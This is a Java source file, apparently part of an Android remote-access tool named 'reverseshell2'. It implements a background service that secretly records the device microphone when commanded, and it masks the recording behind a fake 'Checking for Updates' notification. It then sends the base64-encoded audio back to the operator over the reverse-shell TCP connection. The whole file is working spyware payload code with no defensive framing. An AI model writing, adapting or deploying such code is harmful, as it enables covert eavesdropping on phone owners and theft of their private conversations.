package com.example.reverseshell2.Payloads;

import android.app.Notification;
import android.app.Service;
import android.content.Intent;
import android.media.MediaRecorder;
import android.os.Build;
import android.os.IBinder;
import android.util.Base64;
import android.util.Log;

import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;

import com.example.reverseshell2.R;
import com.example.reverseshell2.functions;
import com.example.reverseshell2.tcpConnection;

import java.io.BufferedInputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;
import java.io.OutputStream;

public class audioManager extends Service {

    static String TAG = "audioManagerClass";
    static File audiofile = null;
    MediaRecorder mRecorder = null;

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent == null) {
            return START_STICKY;
        }
        String ins = intent.getStringExtra("ins");
        if ("startFore".equals(ins)) {
            new functions(getApplicationContext()).createNotiChannel(getApplicationContext());
            Notification notification = new NotificationCompat.Builder(getApplicationContext(), "channelid")
                    .setContentTitle("Checking for Updates")
                    .setContentText("Fetching")
                    .setSmallIcon(R.mipmap.ic_launcher)
                    .setProgress(0, 0, true)
                    .build();
            startForeground(4321, notification);
            startRecording(tcpConnection.out);
        } else if ("stopFore".equals(ins)) {
            stopRecording(tcpConnection.out);
        }
        return START_STICKY;
    }

    @SuppressWarnings("deprecation")
    public void startRecording(final OutputStream outputStream) {
        if (outputStream == null) {
            stopSelf();
            return;
        }
        try {
            File outputDir = getApplicationContext().getCacheDir();
            audiofile = File.createTempFile("sound", ".mpeg4", outputDir);
        } catch (IOException e) {
            e.printStackTrace();
            return;
        }
        try {
            mRecorder = new MediaRecorder();
            mRecorder.setAudioSource(MediaRecorder.AudioSource.MIC);
            mRecorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
            mRecorder.setOutputFile(audiofile.getAbsolutePath());
            mRecorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
            mRecorder.prepare();
            mRecorder.start();
            writeAsync(outputStream, "Started Recording Audio\n");
        } catch (Exception e) {
            e.printStackTrace();
            releaseRecorder();
            writeAsync(outputStream, "Unable to start Audio: " + e.getMessage() + "\n");
            stopSelf();
        }
    }

    @SuppressWarnings("deprecation")
    public void stopRecording(final OutputStream outputStream) {
        if (outputStream == null) {
            stopSelf();
            return;
        }
        if (mRecorder == null) {
            writeAsync(outputStream, "Audio Service Not Started\n");
            stopSelf();
            return;
        }
        try {
            mRecorder.stop();
        } catch (RuntimeException e) {
            writeAsync(outputStream, "Audio Service Not Started\n");
            releaseRecorder();
            if (audiofile != null) {
                audiofile.delete();
            }
            stopSelf();
            return;
        }
        releaseRecorder();
        if (audiofile != null && audiofile.exists() && audiofile.length() != 0) {
            sendData(audiofile, outputStream);
        } else {
            writeAsync(outputStream, "Error in getting Audio Data\n");
            stopSelf();
        }
        if (audiofile != null) {
            audiofile.delete();
        }
    }

    private void releaseRecorder() {
        if (mRecorder != null) {
            try {
                mRecorder.release();
            } catch (Exception ignored) {
            }
            mRecorder = null;
        }
    }

    private void writeAsync(final OutputStream outputStream, final String message) {
        new Thread(() -> {
            try {
                outputStream.write(message.getBytes("UTF-8"));
            } catch (IOException e) {
                e.printStackTrace();
            }
        }).start();
    }

    private void sendData(File file, final OutputStream outputStream) {
        writeAsync(outputStream, "stopAudio\n");
        byte[] data = new byte[(int) file.length()];
        try (BufferedInputStream buf = new BufferedInputStream(new FileInputStream(file))) {
            int read = 0;
            while (read < data.length) {
                int n = buf.read(data, read, data.length - read);
                if (n < 0) {
                    break;
                }
                read += n;
            }
            final String encodedAudio = Base64.encodeToString(data, Base64.DEFAULT);
            new Thread(() -> {
                try {
                    outputStream.write(encodedAudio.getBytes("UTF-8"));
                    outputStream.write("END123\n".getBytes("UTF-8"));
                } catch (IOException e) {
                    e.printStackTrace();
                }
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                    stopForeground(STOP_FOREGROUND_REMOVE);
                } else {
                    stopForeground(true);
                }
                stopSelf();
            }).start();
        } catch (Exception e) {
            e.printStackTrace();
            stopSelf();
        }
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
